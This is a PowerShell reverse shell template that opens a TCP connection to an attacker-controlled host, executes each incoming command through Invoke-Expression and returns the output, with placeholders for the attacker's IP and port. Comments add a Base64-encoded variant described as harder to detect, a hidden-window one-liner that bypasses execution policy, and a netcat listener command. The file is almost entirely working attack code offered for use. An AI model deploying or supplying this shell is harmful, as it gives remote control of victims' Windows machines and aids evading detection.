# PowerShell Reverse Shell Template
# Usage: powershell -ExecutionPolicy Bypass -File powershell_reverse_shell_template.ps1
#
# FILL IN THE FOLLOWING PLACEHOLDERS:

$LHOST = "{{LHOST}}"        # Your IP address (attacker machine)
$LPORT = {{LPORT}}          # Your listening port (e.g., 4444)

# Validate configuration
if ($LHOST -like "*{{*" -or $LPORT -like "*{{*") {
    Write-Host "[!] Error: Please fill in the placeholder values before running" -ForegroundColor Red
    exit 1
}

Write-Host "[+] PowerShell Reverse Shell" -ForegroundColor Green
Write-Host "[+] Connecting to: $LHOST:$LPORT" -ForegroundColor Green

try {
    # Create TCP client
    $client = New-Object System.Net.Sockets.TCPClient($LHOST, $LPORT)
    $stream = $client.GetStream()
    [byte[]]$bytes = 0..65535|%{0}

    # Send initial prompt
    $sendbytes = ([text.encoding]::ASCII).GetBytes("Windows PowerShell running as " + $env:username + " on " + $env:computername + "`n")
    $stream.Write($sendbytes,0,$sendbytes.Length)
    $sendbytes = ([text.encoding]::ASCII).GetBytes('PS ' + (Get-Location).Path + '> ')
    $stream.Write($sendbytes,0,$sendbytes.Length)

    # Main shell loop
    while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0) {
        $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i)

        try {
            # Execute command
            $sendback = (Invoke-Expression -Command $data 2>&1 | Out-String )
        } catch {
            $error[0].ToString() + $error[0].InvocationInfo.PositionMessage
            $sendback = "ERROR: " + $error[0].ToString() + "`n`n"
        }

        # Send output back
        $sendback2 = $sendback + 'PS ' + (Get-Location).Path + '> '
        $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
        $stream.Write($sendbyte,0,$sendbyte.Length)
        $stream.Flush()
    }

    $client.Close()

} catch {
    Write-Host "[!] Connection failed: $_" -ForegroundColor Red
    exit 1
}

<#
Alternative one-liner PowerShell reverse shells:

# Base64 encoded version (harder to detect):
$command = '$client = New-Object System.Net.Sockets.TCPClient("{{LHOST}}",{{LPORT}});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($command)
$encodedCommand = [Convert]::ToBase64String($bytes)
# Use with: powershell -EncodedCommand $encodedCommand

# Simple one-liner:
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("{{LHOST}}",{{LPORT}});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()

# Listener command (on attacker machine):
nc -lvnp {{LPORT}}
#>

# Example usage:
# $LHOST = "10.10.14.5"
# $LPORT = 4444
